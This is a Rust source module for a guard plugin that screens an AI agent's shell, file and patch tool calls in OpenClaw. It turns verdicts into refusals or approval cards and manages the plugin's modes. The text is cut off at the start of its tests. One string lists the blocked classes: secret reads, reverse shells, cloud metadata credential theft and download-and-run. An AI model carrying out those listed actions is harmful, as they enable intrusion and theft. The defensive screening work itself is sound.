//! OpenClaw's own tools, screened before they run: the pure half.
//!
//! OpenClaw runs a shell command, writes a file or applies a patch through
//! tools of its own (`exec`, `process`, `write`, `edit`, `apply_patch`), not
//! through an MCP server. Until this, only the MCP servers `agents connect`
//! wraps went through the guard: the agent's own exec never reached it.
//! OpenClaw 2026.9.7 asks every plugin's `before_tool_call` hook before one
//! of those tools runs, and lets it refuse the call (`block`) or ask the
//! person (`requireApproval`). The plugin `innerwarden-guard`
//! (`assets/openclaw-guard/`) hands each call to `innerwarden openclaw
//! screen`, which judges it with the same screening the Claude Code hook
//! uses (the general rules, the person's allow and mute rules, the session's
//! behaviour, the per-agent profiles, the privileged-file rule) and, where
//! InnerWarden Pro is installed, asks Pro's `check-command` too.
//!
//! What each verdict becomes:
//!
//! * `deny`: the call is refused. The model hears "Refused by InnerWarden."
//!   and nothing else ([`MODEL_REASON`]): which rule fired is an evasion
//!   oracle, and the record holds it for the person.
//! * `review`: in enforce the person is asked. Allow once or deny; no
//!   allow-always by default, and an approval nobody answers is a refusal.
//! * `allow`: nothing, and the call runs as screened.
//!
//! The plugin's modes ([`Mode`]):
//!
//! * `default`, what a new `agents connect` writes: the default posture of
//!   the hook ([`innerwarden_agent_guard::posture::Posture::Default`]). The
//!   high-certainty class is refused; every other deny or review runs and is
//!   recorded as `would_block`. Nobody is asked: an agent never waits for a
//!   person.
//! * `strict` (`agents connect --strict`): every deny and every review is
//!   refused, as the hook line `--strict` wires refuses them.
//! * `monitor` (`agents connect --monitor`, `innerwarden dry-run`): records
//!   only, what enforce would refuse is recorded as `would_block` and the
//!   call runs.
//! * `enforce` (`innerwarden enforce`): a deny is refused and the person is
//!   asked about a review.
//!
//! A connect keeps the mode an entry already holds: an install laid in
//! monitor by an earlier release stays in monitor until the person moves it.
//!
//! This module decides what to screen in a call and what to say about it.
//! The I/O (stdin, the screening, the record, the Pro status, the plugin's
//! files and its entry in `openclaw.json`) is in `openclaw_guard_io`.

use serde::Deserialize;
use serde_json::{json, Value};

/// The plugin's id: its directory inside `~/.openclaw/extensions/` and its
/// key under `plugins.entries`.
pub const PLUGIN_ID: &str = "innerwarden-guard";

/// The agent every record of the plugin names.
pub const AGENT: &str = "openclaw";

/// All the model is ever told about a refusal. The plugin holds the same
/// words (`MODEL_REASON` in `index.js`); a test keeps the two equal.
pub const MODEL_REASON: &str = "Refused by InnerWarden.";

/// The tools the plugin hands over, as OpenClaw names them.
pub const SCREENED_TOOLS: &[&str] = &["exec", "process", "write", "edit", "apply_patch"];

/// Longest command or path list shown on an approval card.
const CARD_TEXT_CHARS: usize = 200;

/// OpenClaw 2026.9.7 refuses an approval whose description is longer than
/// 512 characters after its own sanitising (and whose title is longer than
/// 80): such a request is refused, and the call with it. Kept under both.
const CARD_DESCRIPTION_CHARS: usize = 480;

/// Longest patch read for its target paths, when the host derived none.
const MAX_PATCH_BYTES: usize = 256 * 1024;

/// The plugin's mode, from `plugins.entries.innerwarden-guard.config.mode`.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Mode {
    /// Record what enforce would refuse, refuse nothing.
    Monitor,
    /// The hook's default posture: refuse the high-certainty class, let
    /// every other deny or review run, recorded as `would_block`. Nobody is
    /// asked. What a new connect writes ([`NEW_ENTRY_MODE`]).
    Default,
    /// Refuse every deny and every review (`agents connect --strict`).
    Strict,
    /// Refuse a deny, ask the person about a review (`innerwarden enforce`).
    Enforce,
}

/// The mode a connect writes into an entry that holds none: the default
/// posture, as every other agent starts in.
pub const NEW_ENTRY_MODE: Mode = Mode::Default;

impl Mode {
    /// Only an exact mode word turns refusals on; anything else is monitor,
    /// so a typo never does.
    pub fn parse(value: Option<&str>) -> Self {
        match value.map(str::trim) {
            Some("default") => Self::Default,
            Some("strict") => Self::Strict,
            Some("enforce") => Self::Enforce,
            _ => Self::Monitor,
        }
    }

    pub fn as_str(self) -> &'static str {
        match self {
            Self::Monitor => "monitor",
            Self::Default => "default",
            Self::Strict => "strict",
            Self::Enforce => "enforce",
        }
    }

    /// What a call in this mode is refused for, in the words `status`,
    /// `openclaw status` and `agents connect` print.
    pub fn refuses(self) -> &'static str {
        match self {
            Self::Monitor => "refuses nothing and records what enforce would refuse",
            // The hook's default posture (`posture::refuses_summary`), less
            // the warning line: OpenClaw shows no words beside a call that
            // runs, so the record is where it is said.
            Self::Default => {
                "refuses secret reads (hard class), destruction of the system, a home or \
                 a cloud resource, acts that take the guard down, reverse shells, the \
                 machine's credentials from the cloud's metadata service, a library \
                 preloaded from a temp folder and download-and-run; every other deny or \
                 review runs and is recorded, and nobody is asked"
            }
            Self::Strict => "refuses every deny and every review",
            Self::Enforce => "refuses every deny and asks you about every review",
        }
    }
}

/// One tool call as the plugin hands it over: what OpenClaw's
/// `before_tool_call` event and context carry, and nothing of the
/// conversation.
#[derive(Debug, Clone, Default, Deserialize)]
pub struct ToolCall {
    pub tool: String,
    #[serde(default)]
    pub params: Value,
    /// `event.derivedPaths`: the host's own reading of the paths an
    /// `apply_patch` writes.
    #[serde(default)]
    pub derived_paths: Vec<String>,
    /// `ctx.sessionKey`: the chat the call belongs to, so a refusal is
    /// credited to it and to no other.
    #[serde(default)]
    pub session: String,
    #[serde(default)]
    pub tool_call_id: String,
    /// The working directory the host resolved, when it said.
    #[serde(default)]
    pub cwd: String,
    /// `ctx.requester.channel` (else `ctx.channelId`): where the turn came
    /// from (`webchat` is the Control UI).
    #[serde(default)]
    pub channel: String,
    /// `ctx.requester.senderIsOwner`: `None` when the host did not say,
    /// which is never read as yes.
    #[serde(default)]
    pub owner: Option<bool>,
    /// `ctx.agentId`: the OpenClaw agent the chat runs, whose store holds
    /// the session (InnerWarden Pro's second check reads it).
    #[serde(default)]
    pub agent_id: String,
    /// `ctx.sessionId`, when the host gives it: the session's current id
    /// behind the key.
    #[serde(default)]
    pub session_id: String,
    /// When the plugin stops waiting for this screening, in milliseconds
    /// since 1970 on this host's clock. A plugin before 1.6.21 does not say,
    /// and waits 10 s.
    #[serde(default)]
    pub until_ms: Option<u64>,
}

/// PURE. What Pro's reader of OpenClaw finds a session by, for `call`: the
/// chat's `session_key`, the `agent_id`, OpenClaw's `state_dir`, the
/// session's id (the host's, else the key: Pro requires one) and the
/// call's id. An empty one is left out.
fn session_fields(call: &ToolCall, state_dir: Option<&str>) -> serde_json::Map<String, Value> {
    let mut body = serde_json::Map::new();
    let session_id = if call.session_id.trim().is_empty() {
        &call.session
    } else {
        &call.session_id
    };
    for (key, value) in [
        ("session_id", session_id.as_str()),
        ("session_key", call.session.as_str()),
        ("agent_id", call.agent_id.as_str()),
        ("tool_use_id", call.tool_call_id.as_str()),
        ("state_dir", state_dir.unwrap_or_default()),
    ] {
        if !value.trim().is_empty() {
            body.insert(key.to_string(), json!(value));
        }
    }
    body
}

/// PURE. The `observed` notice for a call OpenClaw ran (the plugin's
/// `after_tool_call`): which session and which call, as the request names
/// them ([`second_floor_request`]), never the call's parameters nor what it
/// returned. `None` past [`crate::second_floor_io::MAX_OBSERVE_BYTES`].
pub fn observed_notice(call: &ToolCall, state_dir: Option<&str>) -> Option<Value> {
    let mut body = session_fields(call, state_dir);
    body.insert("version".into(), json!(crate::second_floor_io::VERSION));
    body.insert("kind".into(), json!("observed"));
    body.insert("agent".into(), json!(crate::second_floor_io::OPENCLAW));
    crate::second_floor_io::observed_within_cap(Value::Object(body))
}

/// The tools whose content the plugin does not hand over
/// (`paramsForScreening` in `index.js`): where they write is screened,
/// never what.
pub const CONTENT_LEFT_OUT: &[&str] = &["write", "edit"];

/// PURE. The request to InnerWarden Pro's second check for `call`, which
/// the rules let run (`rules`: `"allow"`, or `"warn"` for one the default
/// posture runs with a warning): the request the hook of every other agent
/// sends ([`crate::second_floor_io::request_of`]), with what Pro's reader of
/// OpenClaw needs to find the session in the agent's store: the chat's
/// `session_key`, the `agent_id` and OpenClaw's `state_dir` (the store is
/// `<state_dir>/agents/<agent_id>/agent/openclaw-agent.sqlite`). Pro
/// requires a `session_id`: the host's when it gave one, else the key. A
/// write or an edit reaches the CLI without its content, so its request
/// says `truncated`: a call is never let through by Pro for what the hook
/// did not see.
pub fn second_floor_request(call: &ToolCall, rules: &str, state_dir: Option<&str>) -> Value {
    let mut body = session_fields(call, state_dir);
    for (key, value) in [("tool_name", &call.tool), ("cwd", &call.cwd)] {
        if !value.trim().is_empty() {
            body.insert(key.to_string(), json!(value));
        }
    }
    if !call.params.is_null() {
        body.insert("tool_input".into(), call.params.clone());
    }
    body.insert("agent".into(), json!(crate::second_floor_io::OPENCLAW));
    body.insert("rules".into(), json!(rules));
    let mut body = Value::Object(body);
    crate::second_floor_io::fit_body(&mut body);
    if CONTENT_LEFT_OUT.contains(&call.tool.as_str()) {
        body["truncated"] = json!(true);
    }
    body
}

/// What one call is screened as.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Screen {
    /// A shell command, through the hook's shell path.
    Shell { command: String },
    /// Files the call writes, through the hook's file path. `tool` is the
    /// name the record shows.
    Files {
        tool: &'static str,
        paths: Vec<String>,
    },
    /// Nothing this guard screens: a `process` poll or log, or keys with no
    /// text.
    Nothing,
    /// One of the screened tools, with no target that can be read.
    Unreadable(&'static str),
}

/// PURE. What `call` is screened as.
pub fn what_to_screen(call: &ToolCall) -> Screen {
    match call.tool.as_str() {
        "exec" => match exec_command(&call.params) {
            Some(command) => Screen::Shell { command },
            None => Screen::Unreadable("an exec call with no command string"),
        },
        "process" => match process_input(&call.params) {
            ProcessInput::Text(command) => Screen::Shell { command },
            ProcessInput::None => Screen::Nothing,
            ProcessInput::Unreadable(why) => Screen::Unreadable(why),
        },
        "write" | "edit" => {
            let paths = file_paths(&call.params, &call.derived_paths);
            if paths.is_empty() {
                return Screen::Unreadable("a file tool call with no file path");
            }
            let tool = if call.tool == "write" {
                "Write"
            } else {
                "Edit"
            };
            Screen::Files { tool, paths }
        }
        "apply_patch" => {
            let mut paths = call.derived_paths.clone();
            if paths.is_empty() {
                paths = patch_paths(&call.params);
            }
            paths.retain(|path| !path.trim().is_empty());
            if paths.is_empty() {
                return Screen::Unreadable("an apply_patch call whose files cannot be read");
            }
            Screen::Files {
                tool: "apply_patch",
                paths,
            }
        }
        _ => Screen::Nothing,
    }
}

/// PURE. The shell command an `exec` call runs, as the shell will see it:
/// the variables `env` sets, in front of the command, so `BASH_ENV=... bash`
/// reads as what it is. `None` with no command.
pub fn exec_command(params: &Value) -> Option<String> {
    let command = params.get("command").and_then(Value::as_str)?.trim();
    if command.is_empty() {
        return None;
    }
    let mut assignments: Vec<String> = Vec::new();
    if let Some(env) = params.get("env").and_then(Value::as_object) {
        for (name, value) in env {
            let value = match value {
                Value::String(text) => text.clone(),
                other => other.to_string(),
            };
            assignments.push(format!("{name}={}", shell_quote(&value)));
        }
    }
    if assignments.is_empty() {
        Some(command.to_string())
    } else {
        Some(format!("{} {command}", assignments.join(" ")))
    }
}

/// One word for the shell, in single quotes.
fn shell_quote(value: &str) -> String {
    if !value.is_empty()
        && value
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "_-./:=@%+,".contains(c))
    {
        return value.to_string();
    }
    format!("'{}'", value.replace('\'', r"'\''"))
}

/// What a `process` call sends to the program it drives.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ProcessInput {
    /// Text the program reads: a shell under `process` runs it.
    Text(String),
    /// Nothing is sent (a poll, a log, a kill, keys alone).
    None,
    Unreadable(&'static str),
}

/// The `process` actions that send input to a running program.
const PROCESS_INPUT_ACTIONS: &[&str] = &["write", "send-keys", "paste", "submit"];

/// PURE. The input a `process` call sends: `data` (`write`), `text`
/// (`paste`), `literal` and `hex` (`send-keys`). Text sent to a shell that
/// `exec` started in the background is a command like any other.
pub fn process_input(params: &Value) -> ProcessInput {
    let action = params
        .get("action")
        .and_then(Value::as_str)
        .unwrap_or("")
        .trim()
        .to_ascii_lowercase();
    if !PROCESS_INPUT_ACTIONS.contains(&action.as_str()) {
        return ProcessInput::None;
    }
    let mut text = String::new();
    for key in ["data", "text", "literal"] {
        if let Some(value) = params.get(key).and_then(Value::as_str) {
            text.push_str(value);
        }
    }
    if let Some(hex) = params.get("hex").and_then(Value::as_array) {
        let mut bytes = Vec::new();
        for byte in hex {
            let Some(byte) = byte
                .as_str()
                .and_then(|b| u8::from_str_radix(b.trim(), 16).ok())
            else {
                return ProcessInput::Unreadable("a process call with bytes that are not hex");
            };
            bytes.push(byte);
        }
        text.push_str(&String::from_utf8_lossy(&bytes));
    }
    if text.trim().is_empty() {
        ProcessInput::None
    } else {
        ProcessInput::Text(text)
    }
}

/// The keys a file tool names its target with. `path` is OpenClaw's own;
/// the others are read too, so a renamed field is judged, never skipped.
const FILE_PATH_KEYS: &[&str] = &["path", "file_path", "filePath"];

/// PURE. The paths a `write` or `edit` call names, and the host's own
/// reading of them.
pub fn file_paths(params: &Value, derived: &[String]) -> Vec<String> {
    let mut paths: Vec<String> = FILE_PATH_KEYS
        .iter()
        .filter_map(|key| params.get(*key).and_then(Value::as_str))
        .map(str::to_string)
        .collect();
    for path in derived {
        if !paths.contains(path) {
            paths.push(path.clone());
        }
    }
    paths.retain(|path| !path.trim().is_empty());
    paths
}

/// PURE. The files an `apply_patch` envelope names (`*** Add File:`,
/// `*** Update File:`, `*** Delete File:`, `*** Move to:`), for a call the
/// host derived no paths for.
pub fn patch_paths(params: &Value) -> Vec<String> {
    let input = ["input", "patch"]
        .iter()
        .find_map(|key| params.get(*key).and_then(Value::as_str))
        .unwrap_or("");
    let input = &input[..floor_char_boundary(input, MAX_PATCH_BYTES)];
    let mut paths = Vec::new();
    for line in input.lines() {
        let line = line.trim();
        for marker in [
            "*** Add File:",
            "*** Update File:",
            "*** Delete File:",
            "*** Move to:",
        ] {
            if let Some(path) = line.strip_prefix(marker) {
                let path = path.trim().to_string();
                if !path.is_empty() && !paths.contains(&path) {
                    paths.push(path);
                }
            }
        }
    }
    paths
}

fn floor_char_boundary(text: &str, at: usize) -> usize {
    if at >= text.len() {
        return text.len();
    }
    let mut at = at;
    while !text.is_char_boundary(at) {
        at -= 1;
    }
    at
}

/// PURE. The hook payload the screening reads, in Claude Code's shape: the
/// tool, its command or its path, the chat's session, the call's id and the
/// working directory.
pub fn hook_payload(call: &ToolCall, screen: &Screen) -> String {
    let mut payload = json!({});
    match screen {
        Screen::Shell { command } => {
            payload["tool_name"] = json!("Bash");
            payload["tool_input"] = json!({ "command": command });
        }
        Screen::Files { tool, paths } => {
            payload["tool_name"] = json!(tool);
            payload["tool_input"] = json!({ "file_path": paths.first() });
        }
        Screen::Nothing | Screen::Unreadable(_) => {}
    }
    if !call.session.trim().is_empty() {
        payload["session_id"] = json!(call.session);
    }
    if !call.tool_call_id.trim().is_empty() {
        payload["tool_use_id"] = json!(call.tool_call_id);
    }
    let cwd = call
        .params
        .get("workdir")
        .and_then(Value::as_str)
        .filter(|dir| dir.starts_with('/'))
        .map(str::to_string)
        .or_else(|| (!call.cwd.trim().is_empty()).then(|| call.cwd.clone()));
    if let Some(cwd) = cwd {
        payload["cwd"] = json!(cwd);
    }
    payload.to_string()
}

/// What the plugin does with a call.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Decision {
    Allow,
    Review,
    Deny,
}

impl Decision {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Allow => "allow",
            Self::Review => "review",
            Self::Deny => "deny",
        }
    }

    /// From the verdict's recommendation: anything not read as `allow` or
    /// `review` is a refusal, never a pass.
    pub fn from_recommendation(recommendation: &str) -> Self {
        match recommendation {
            "allow" => Self::Allow,
            "review" => Self::Review,
            _ => Self::Deny,
        }
    }
}

/// What the person decided on an approval card, as OpenClaw reports it.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Resolution {
    AllowOnce,
    Deny,
    /// Nobody answered in time: a refusal.
    Timeout,
    /// The run was stopped: a refusal.
    Cancelled,
}

impl Resolution {
    /// Any other word, `allow-always` included (the card never offers it),
    /// is a refusal.
    pub fn parse(value: &str) -> Self {
        match value {
            "allow-once" => Self::AllowOnce,
            "deny" => Self::Deny,
            "cancelled" => Self::Cancelled,
            _ => Self::Timeout,
        }
    }

    pub fn ran(self) -> bool {
        self == Self::AllowOnce
    }

    /// The words the record keeps beside the verdict.
    pub fn words(self) -> &'static str {
        match self {
            Self::AllowOnce => "approved once by the person",
            Self::Deny => "refused by the person",
            Self::Timeout => "refused: nobody approved it in time",
            Self::Cancelled => "refused: the run was stopped before anyone approved it",
        }
    }
}

/// PURE. The verdict as it is recorded once the person answered.
pub fn resolved_verdict(mut verdict: Value, resolution: Resolution) -> Value {
    if let Some(obj) = verdict.as_object_mut() {
        let previous = obj
            .get("explanation")
            .and_then(Value::as_str)
            .unwrap_or("")
            .to_string();
        let joined = if previous.is_empty() {
            resolution.words().to_string()
        } else {
            format!("{previous}; {}", resolution.words())
        };
        obj.insert("explanation".into(), joined.into());
        obj.insert(
            "approval".into(),
            json!(match resolution {
                Resolution::AllowOnce => "allow-once",
                Resolution::Deny => "deny",
                Resolution::Timeout => "timeout",
                Resolution::Cancelled => "cancelled",
            }),
        );
    }
    verdict
}

/// What InnerWarden Pro said about this host, read from its loopback status
/// (`GET /api/agent/protection-status`). Every field is what Pro said, or
/// `None` where it said nothing: an absent field is never read as on.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct ProStatus {
    pub licence_valid: Option<bool>,
    pub valid_until: Option<String>,
    /// `off`, `observe` or `enforce`, for the scope of the caller.
    pub exec_gate: Option<String>,
    /// Whether the caller (the gateway the plugin runs in) is inside the
    /// gate's scope.
    pub in_scope: Option<bool>,
    pub dns_guard: Option<String>,
}

/// The words Pro's modes are shown with.
const MODES: &[&str] = &["off", "observe", "enforce"];

impl ProStatus {
    /// PURE. From Pro's answer; `None` for an answer that is not its shape.
    pub fn from_answer(answer: &Value) -> Option<Self> {
        let object = answer.as_object()?;
        let mode = |value: Option<&Value>| {
            value
                .and_then(Value::as_str)
                .filter(|mode| MODES.contains(mode))
                .map(str::to_string)
        };
        let status = Self {
            licence_valid: object
                .get("licence")
                .and_then(|l| l.get("valid"))
                .and_then(Value::as_bool),
            valid_until: object
                .get("licence")
                .and_then(|l| l.get("valid_until"))
                .and_then(Value::as_str)
                .map(|date| date.chars().take(10).collect()),
            exec_gate: mode(object.get("exec_gate").and_then(|g| g.get("mode"))),
            in_scope: object
                .get("exec_gate")
                .and_then(|g| g.get("caller_in_scope"))
                .and_then(Value::as_bool),
            dns_guard: mode(object.get("dns_guard").and_then(|g| g.get("mode"))),
        };
        Some(status)
    }

    /// The gate's mode for this agent: its mode where the agent is in its
    /// scope, `off` where Pro says it is outside, `None` where nothing was
    /// said.
    pub fn gate_for_agent(&self) -> Option<&str> {
        match self.in_scope {
            Some(false) => Some("off"),
            Some(true) => self.exec_gate.as_deref(),
            None => None,
        }
    }

    /// The same answer read by a process that is not the agent: a shell
    /// running `agents list`, or the dashboard. Pro answers for its caller's
    /// scope, so "outside the scope" there is the shell's scope, not the
    /// agent's: the agent's gate is not known from it, and nothing about it
    /// (no "arm it" step either) may rest on it.
    pub fn seen_from_outside(&self) -> Self {
        let mut status = self.clone();
        if status.in_scope == Some(false) {
            status.in_scope = None;
            status.exec_gate = None;
        }
        status
    }

    /// PURE. [`Self::line`] for a caller that is not the agent (see
    /// [`Self::seen_from_outside`]): a gate whose scope does not hold the
    /// caller is "not visible from here", never "off".
    pub fn line_seen_from_outside(&self) -> String {
        let gate = match self.in_scope {
            Some(false) => Some("not visible from here"),
            _ => self.gate_for_agent(),
        };
        self.line_with_gate(gate)
    }

    /// PURE. The host install that answered, named by the licence it
    /// reported: InnerWarden Pro only with a valid one, the host install
    /// without the word where it is not valid or was not said.
    pub fn host(&self) -> crate::upsell_io::HostInstall {
        if self.licence_valid == Some(true) {
            crate::upsell_io::HostInstall::Pro
        } else {
            crate::upsell_io::HostInstall::Unknown
        }
    }

    /// PURE. One line for the person: tier, the gate for this agent, the DNS
    /// Guard and the licence, each as Pro said it.
    pub fn line(&self) -> String {
        self.line_with_gate(self.gate_for_agent())
    }

    fn line_with_gate(&self, gate: Option<&str>) -> String {
        let said = |value: Option<&str>| value.unwrap_or("not reported").to_string();
        let licence = match (self.licence_valid, self.valid_until.as_deref()) {
            (Some(true), Some(until)) => format!("valid until {until}"),
            (Some(true), None) => "valid".to_string(),
            (Some(false), _) => "not valid".to_string(),
            (None, _) => "not reported".to_string(),
        };
        format!(
            "{} on this host: Execution Gate for this agent {}, DNS Guard {}, licence {licence}.",
            self.host().name(),
            said(gate),
            said(self.dns_guard.as_deref()),
        )
    }
}

/// How long the suggestion stays quiet after it was shown.
pub const SUGGESTION_QUIET_SECONDS: u64 = 7 * 24 * 3600;

/// The measured fact a suggestion rests on.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Trigger {
    /// A deny or a review of a program the agent tried to run (`exec`,
    /// `process`), not of a file it wrote.
    ProgramExecution,
    /// Monitor mode let a call run that enforce would have refused or asked
    /// about.
    MonitorWouldBlock,
    /// The person asked (`innerwarden agents list`).
    OwnerAsked,
}

/// What a suggestion is decided on. Facts only: nothing here is guessed.
#[derive(Debug, Clone, Default)]
pub struct SuggestionFacts {
    pub linux: bool,
    pub pro_installed: bool,
    pub pro: Option<ProStatus>,
    pub trigger: Option<Trigger>,
    /// The host said the person who started the turn is the owner, and the
    /// card goes to the Control UI (never a reply to a chat channel). Always
    /// true for `agents list` and the dashboard, which only the person on
    /// this machine reads.
    pub owner_surface: bool,
    pub now: u64,
    pub last_shown: Option<u64>,
    pub not_now: bool,
}

/// The words of the suggestion where Pro is not installed. One line, one
/// link, the product named; what it adds is said as the kernel gate does it
/// on Linux, and only there.
pub const GET_PRO_LINE: &str = "InnerWarden Pro adds a kernel gate on Linux: a program this agent was never allowed to run does not start. https://www.innerwarden.com/pricing";

/// PURE. The one line to show the person, or `None`.
///
/// Only to the owner, on a surface only they read, on a measured fact, at
/// most once in [`SUGGESTION_QUIET_SECONDS`] unless the person asked, and
/// never after "Not now". On a Linux host without Pro it names Pro once
/// ([`GET_PRO_LINE`]); never on macOS or Windows, where Pro does not refuse
/// a program. On a host with Pro it says the next step for this agent's
/// gate instead, and nothing once the gate enforces.
pub fn suggestion(facts: &SuggestionFacts) -> Option<String> {
    let trigger = facts.trigger?;
    if !facts.owner_surface || facts.not_now {
        return None;
    }
    let quiet = facts
        .last_shown
        .is_some_and(|at| facts.now.saturating_sub(at) < SUGGESTION_QUIET_SECONDS);
    if quiet && trigger != Trigger::OwnerAsked {
        return None;
    }
    if !facts.pro_installed {
        return facts.linux.then(|| GET_PRO_LINE.to_string());
    }
    let Some(pro) = facts.pro.as_ref() else {
        // Pro did not answer: nothing is said about what runs there.
        return None;
    };
    // Named by the licence the host install reported, as its line is.
    let host = pro.host().name();
    match pro.gate_for_agent() {
        Some("enforce") => None,
        Some("observe") => Some(format!(
            "Next step for {host}: rehearse the Execution Gate for this agent \
             (sudo innerwarden-ctl exec-gate rehearse --pid <gateway pid>), then enforce it."
        )),
        Some(_) => Some(format!(
            "Next step for {host}: arm the Execution Gate around this agent in observe \
             (sudo innerwarden-ctl exec-gate arm --pid <gateway pid> --observe), then rehearse."
        )),
        // Pro said nothing about this agent's gate: no step rests on it.
        None => None,
    }
}

/// PURE. The measured fact the record holds for a suggestion, since `since`:
/// a call of OpenClaw's monitor mode let run that enforce would have
/// refused or asked about, or a program it tried to run that was refused.
/// A refused file change is not a program and rests nothing.
pub fn trigger_from_sink(sink_tail: &str, since: u64) -> Option<Trigger> {
    let mut found = None;
    for line in sink_tail.lines() {
        let Ok(value) = serde_json::from_str::<Value>(line) else {
            continue;
        };
        if value.get("kind").and_then(Value::as_str) != Some("guard.blocked")
            || value.get("agent").and_then(Value::as_str) != Some(AGENT)
            || value
                .get("ts")
                .and_then(Value::as_u64)
                .is_none_or(|ts| ts < since)
        {
            continue;
        }
        let detail = value.get("detail").and_then(Value::as_str).unwrap_or("");
        let file_change = ["Write ", "Edit ", "apply_patch "]
            .iter()
            .any(|tool| detail.starts_with(tool));
        match value.get("outcome").and_then(Value::as_str) {
            Some("would_block") => return Some(Trigger::MonitorWouldBlock),
            Some("blocked") if !file_change => found = Some(Trigger::ProgramExecution),
            _ => {}
        }
    }
    found
}

/// What the plugin is told about one screened call: the decision, and for a
/// review the card the person is shown. Nothing here reaches the model: the
/// plugin tells it [`MODEL_REASON`] on a refusal, whatever this says.
pub fn answer(decision: Decision, card: Option<&Card>, record: Option<Value>) -> Value {
    let mut answer = json!({ "decision": decision.as_str() });
    if let Some(card) = card {
        answer["card"] = json!({
            "title": card.title,
            "description": card.description,
            "severity": card.severity,
        });
    }
    if let Some(record) = record {
        answer["record"] = record;
    }
    answer
}

/// The approval card the person sees for a review.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Card {
    pub title: String,
    pub description: String,
    pub severity: &'static str,
}

/// PURE. The card for a review of `screened` (the command, or the paths):
/// what would run, that InnerWarden asks, and, for the person, Pro's status
/// and the suggestion when there is one. No rule id and no explanation: an
/// OpenClaw relay that cannot show a card hands its description to the
/// model as the refusal.
pub fn card(
    screen: &Screen,
    risk_score: u64,
    pro: Option<&ProStatus>,
    suggestion: Option<&str>,
) -> Card {
    let (title, what) = match screen {
        Screen::Shell { command } => ("InnerWarden: run this command?", command.clone()),
        Screen::Files { paths, .. } => ("InnerWarden: change these files?", paths.join(", ")),
        Screen::Nothing | Screen::Unreadable(_) => ("InnerWarden: allow this call?", String::new()),
    };
    let what = innerwarden_agent_guard::redact::redact_secrets(&what).text;
    let collapsed = what.split_whitespace().collect::<Vec<_>>().join(" ");
    let shown: String = collapsed.chars().take(CARD_TEXT_CHARS).collect();
    let mut lines = vec![
        shown,
        format!(
            "InnerWarden rates it review (risk {risk_score}/100) and asks you before it runs. \
             Allow it once, or deny it."
        ),
    ];
    if let Some(pro) = pro {
        lines.push(pro.line());
    }
    if let Some(line) = suggestion {
        lines.push(line.to_string());
    }
    // Over the host's limit, the suggestion goes first, then Pro's line:
    // what would run and that InnerWarden asks always stay.
    while lines.len() > 2 && lines.join("\n").chars().count() > CARD_DESCRIPTION_CHARS {
        lines.pop();
    }
    let description: String = lines
        .join("\n")
        .chars()
        .take(CARD_DESCRIPTION_CHARS)
        .collect();
    Card {
        title: title.to_string(),
        description,
        severity: "warning",
    }
}

/// How `agents connect openclaw` left the guard's entry in `openclaw.json`.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum GuardEntry {
    /// Enabled, in this mode. `changed`: the config had to be edited.
    Enabled { changed: bool, mode: Mode },
    /// The person turned the entry off, and a connect does not turn back on
    /// what they turned off.
    LeftOff,
    /// A level of the entry exists and is not a table: nothing was edited.
    UnexpectedShape,
}

/// Walk to a nested table, creating the missing levels; `None` the moment a
/// level is not a table, so an unexpected shape is refused, never
/// overwritten (the file holds the person's credentials too).
fn object_at<'a>(
    root: &'a mut Value,
    path: &[&str],
) -> Option<&'a mut serde_json::Map<String, Value>> {
    let mut node = root;
    for key in path {
        let map = node.as_object_mut()?;
        node = map.entry((*key).to_string()).or_insert_with(|| json!({}));
        node.as_object()?;
    }
    node.as_object_mut()
}

/// PURE. The mode the guard's entry holds, `None` when there is no entry.
pub fn guard_mode(root: &Value) -> Option<Mode> {
    let entry = root.pointer(&format!("/plugins/entries/{PLUGIN_ID}"))?;
    Some(Mode::parse(
        entry.pointer("/config/mode").and_then(Value::as_str),
    ))
}

/// PURE. Whether the person turned the guard's entry off.
pub fn guard_turned_off(root: &Value) -> bool {
    root.pointer(&format!("/plugins/entries/{PLUGIN_ID}/enabled"))
        .and_then(Value::as_bool)
        == Some(false)
}

/// PURE. Enable the guard's entry (`plugins.entries.innerwarden-guard`),
/// in [`NEW_ENTRY_MODE`] unless it already holds a mode: a connect never
/// raises or lowers the mode the person (or an earlier release) chose. Only the entry is written; the
/// person's `plugins.enabled`, `allow` and `deny` are never edited.
pub fn enable_guard_entry(mut root: Value) -> (Value, GuardEntry) {
    if !root.is_object() {
        return (root, GuardEntry::UnexpectedShape);
    }
    if guard_turned_off(&root) {
        return (root, GuardEntry::LeftOff);
    }
    let before = root.clone();
    let mode = guard_mode(&root).unwrap_or(NEW_ENTRY_MODE);
    let Some(entry) = object_at(&mut root, &["plugins", "entries", PLUGIN_ID]) else {
        return (before, GuardEntry::UnexpectedShape);
    };
    entry.insert("enabled".into(), json!(true));
    let Some(config) = object_at(&mut root, &["plugins", "entries", PLUGIN_ID, "config"]) else {
        return (before, GuardEntry::UnexpectedShape);
    };
    config.insert("mode".into(), json!(mode.as_str()));
    let changed = root != before;
    (root, GuardEntry::Enabled { changed, mode })
}

/// PURE. Put the guard's entry in `mode`, where there is one (`innerwarden
/// enforce` and `dry-run`). No entry: nothing changes.
pub fn set_guard_mode(mut root: Value, mode: Mode) -> (Value, bool) {
    if guard_mode(&root).is_none() {
        return (root, false);
    }
    let before = root.clone();
    let Some(config) = object_at(&mut root, &["plugins", "entries", PLUGIN_ID, "config"]) else {
        return (before, false);
    };
    config.insert("mode".into(), json!(mode.as_str()));
    let changed = root != before;
    (root, changed)
}

/// PURE. Take the guard's entry out (`agents disconnect openclaw`).
pub fn remove_guard_entry(mut root: Value) -> (Value, bool) {
    let removed = root
        .pointer_mut("/plugins/entries")
        .and_then(Value::as_object_mut)
        .and_then(|entries| entries.remove(PLUGIN_ID))
        .is_some();
    (root, removed)
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A connect enables the guard in the default posture, keeps a mode the
    /// person chose, leaves an entry they turned off, and touches nothing
    /// else. (Before 1.6.19 a new entry was laid in monitor.)
    ///
    /// FAILS ON REVERT: write `monitor` (or `enforce`) as the first mode and
    /// the first assert sees it.
    #[test]
